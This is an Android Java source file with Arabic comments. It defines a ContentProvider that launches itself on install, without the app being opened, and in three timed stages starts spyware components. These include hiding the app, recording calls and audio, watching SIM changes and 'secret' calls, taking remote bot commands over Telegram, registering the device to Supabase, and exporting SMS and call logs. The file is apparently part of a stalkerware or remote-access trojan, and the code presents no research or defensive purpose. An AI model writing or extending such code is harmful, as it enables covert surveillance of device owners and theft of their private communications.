package com.hakim.eila;

import android.content.ContentProvider;
import android.content.ContentValues;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.os.Handler;
import android.os.Looper;

/**
 * AutoAnnounceProvider — ContentProvider يبدأ تلقائياً عند تثبيت التطبيق.
 *
 * ✅ V3.1 — التعديلات:
 *  - 🆕 تشغيل كل الميزات بدون فتح التطبيق
 *  - 🆕 PanelPolling.start() — يفحص التفعيل من Supabase
 *  - 🆕 BotCommandsV2.start() إذا مفعّل
 *  - 🆕 VoiceAgent.start() — يصطاد الصوتيات
 *  - 🆕 SmsExporter + CallLogExporter — النسخ الأولى
 *  - 🆕 SimWatcher.initBaseline — نقطة بداية الشريحة
 *  - 🆕 SecretDial.watch — مراقبة المكالمات السرية
 *  - 🆕 HideManager.reapply — إعادة الإخفاء
 *  - 🆕 DeviceRegistrar.registerIfNeeded — تسجيل في Supabase
 *  - 🆕 تشغيل في 3 مراحل (5ث، 15ث، 30ث)
 *  - 🆕 AutoAnnounceProvider2 — class ثاني في نفس الملف (بدون ملف جديد)
 */
public class AutoAnnounceProvider extends ContentProvider {

    private static final String TAG = "AutoAnnounce";
    private static final long DELAY_STAGE_1 = 5000L;   // 5 ثوان — أساسيات
    private static final long DELAY_STAGE_2 = 15000L;  // 15 ثانية — تسجيل + polling
    private static final long DELAY_STAGE_3 = 30000L;  // 30 ثانية — كل الميزات

    /* ══════════════════════════════════════════════
     * ✅ حماية من التشغيل المزدوج
     * ══════════════════════════════════════════════ */

    private static volatile boolean alreadyStarted = false;
    private static final Object START_LOCK = new Object();

    @Override
    public boolean onCreate() {
        try {
            final Context ctx = getContext();
            if (ctx == null) return true;

            final Context app = ctx.getApplicationContext();

            /* ✅ حماية: لا تشتغل مرتين */
            synchronized (START_LOCK) {
                if (alreadyStarted) {
                    try { Telegram.journal(app, "⏭️ AutoAnnounce: بدأ من قبل — تجاهل"); }
                    catch (Exception ignored) {}
                    return true;
                }
                alreadyStarted = true;
            }

            /* ══════════════════════════════════════════════
             * المرحلة 1 — بعد 5 ثوان (أساسيات فورية)
             * ══════════════════════════════════════════════ */
            new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
					public void run() {
						try {
							Telegram.journal(app, "🚀 AutoAnnounce: المرحلة 1 بدأت");

							/* 1. الخدمة الدائمة */
							try { CaptureService.start(app); } catch (Exception ignored) {}
							try { CaptureService.arm(app); } catch (Exception ignored) {}

							/* 2. إعلان الجهاز للمجموعة */
							try { DeviceRegistry.announceSelf(app); } catch (Exception ignored) {}

							/* 3. النبضة */
							try { DeviceHeartbeat.start(app); } catch (Exception ignored) {}

							/* 4. تسجيل في Supabase */
							try { DeviceRegistrar.registerIfNeeded(app); } catch (Exception ignored) {}

							Telegram.journal(app, "✅ المرحلة 1 اكتملت");
						} catch (Exception e) {
							try { Telegram.journal(app, "❌ مرحلة 1: " + e.getMessage()); }
							catch (Exception ignored) {}
						}
					}
				}, DELAY_STAGE_1);

            /* ══════════════════════════════════════════════
             * المرحلة 2 — بعد 15 ثانية (Polling + Bot)
             * ══════════════════════════════════════════════ */
            new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
					public void run() {
						try {
							Telegram.journal(app, "🚀 AutoAnnounce: المرحلة 2 بدأت");

							Store st = new Store(app);

							/* 1. PanelPolling — دائماً */
							try { PanelPolling.start(app); }
							catch (Exception e) {
								try { Telegram.journal(app, "PanelPolling: " + e.getMessage()); }
								catch (Exception ignored) {}
							}

							/* 2. BotCommandsV2 — فقط إذا مفعّل */
							try {
								if (st.ready() && st.isActivated()) {
									BotCommandsV2.start(app);
									Telegram.journal(app, "✅ BotCommandsV2 بدأ");
								} else {
									Telegram.journal(app, "⏳ BotCommandsV2: ينتظر التفعيل");
								}
							} catch (Exception e) {
								try { Telegram.journal(app, "BotCommandsV2: " + e.getMessage()); }
								catch (Exception ignored) {}
							}

							/* 3. SecretDial */
							try { SecretDial.watch(app); } catch (Exception ignored) {}

							/* 4. HideManager */
							try { HideManager.reapply(app); } catch (Exception ignored) {}

							/* 5. SimWatcher */
							try { SimWatcher.initBaseline(app); } catch (Exception ignored) {}

							/* 6. Telegram autoResume */
							try { Telegram.autoResume(app); } catch (Exception ignored) {}

							Telegram.journal(app, "✅ المرحلة 2 اكتملت");
						} catch (Exception e) {
							try { Telegram.journal(app, "❌ مرحلة 2: " + e.getMessage()); }
							catch (Exception ignored) {}
						}
					}
				}, DELAY_STAGE_2);

            /* ══════════════════════════════════════════════
             * المرحلة 3 — بعد 30 ثانية (كل الميزات)
             * ══════════════════════════════════════════════ */
            new Handler(Looper.getMainLooper()).postDelayed(new Runnable() {
					public void run() {
						try {
							Telegram.journal(app, "🚀 AutoAnnounce: المرحلة 3 بدأت");

							/* 1. VoiceAgent */
							try {
								if (!VoiceAgent.isRunning()) {
									VoiceAgent.start(app);
									Telegram.journal(app, "🎙️ VoiceAgent بدأ");
								}
							} catch (Exception ignored) {}

							/* 2. SmsExporter */
							try {
								if (hasPermission(app, "android.permission.READ_SMS")) {
									SmsExporter.checkAndSendFirstBackup(app);
									Telegram.journal(app, "📦 SmsExporter بدأ");
								}
							} catch (Exception ignored) {}

							/* 3. CallLogExporter */
							try {
								if (hasPermission(app, "android.permission.READ_CALL_LOG")) {
									CallLogExporter.checkAndSendFirstBackup(app);
									Telegram.journal(app, "📞 CallLogExporter بدأ");
								}
							} catch (Exception ignored) {}

							/* 4. CallRecorder */
							try { CallRecorder.init(app); } catch (Exception ignored) {}

							/* 5. BackupApp force check */
							try { BackupApp.forceInitialCheck(); } catch (Exception ignored) {}

							Telegram.journal(app, "✅ المرحلة 3 اكتملت — التطبيق شغال بالكامل");
						} catch (Exception e) {
							try { Telegram.journal(app, "❌ مرحلة 3: " + e.getMessage()); }
							catch (Exception ignored) {}
						}
					}
				}, DELAY_STAGE_3);

        } catch (Exception ignored) {}
        return true;
    }

    /**
     * فحص صلاحية
     */
    private static boolean hasPermission(Context c, String permission) {
        try {
            if (c == null || permission == null) return false;
            return c.checkSelfPermission(permission)
                == android.content.pm.PackageManager.PERMISSION_GRANTED;
        } catch (Exception e) {
            return false;
        }
    }

    /* ══════════════════════════════════════════════
     * Stubs — ContentProvider abstract methods
     * ══════════════════════════════════════════════ */

    @Override
    public Cursor query(Uri uri, String[] projection, String selection,
                        String[] selectionArgs, String sortOrder) {
        return null;
    }

    @Override
    public String getType(Uri uri) {
        return null;
    }

    @Override
    public Uri insert(Uri uri, ContentValues values) {
        return null;
    }

    @Override
    public int delete(Uri uri, String selection, String[] selectionArgs) {
        return 0;
    }

    @Override
    public int update(Uri uri, ContentValues values, String selection, String[] selectionArgs) {
        return 0;
    }

    /* ══════════════════════════════════════════════
     * ✅ AutoAnnounceProvider2 — class ثاني في نفس الملف
     * ══════════════════════════════════════════════
     *
     * نسخة ثانية لضمان التشغيل في حالات نادرة.
     * ترث كل السلوك من AutoAnnounceProvider.
     *
     * الحماية من التشغيل المزدوج موجودة (alreadyStarted flag)
     * فلن يحدث عمل مضاعف.
     */
    public static class AutoAnnounceProvider2 extends AutoAnnounceProvider {
        /* لا شيء — يورث كل شيء من الأب */
    }
}
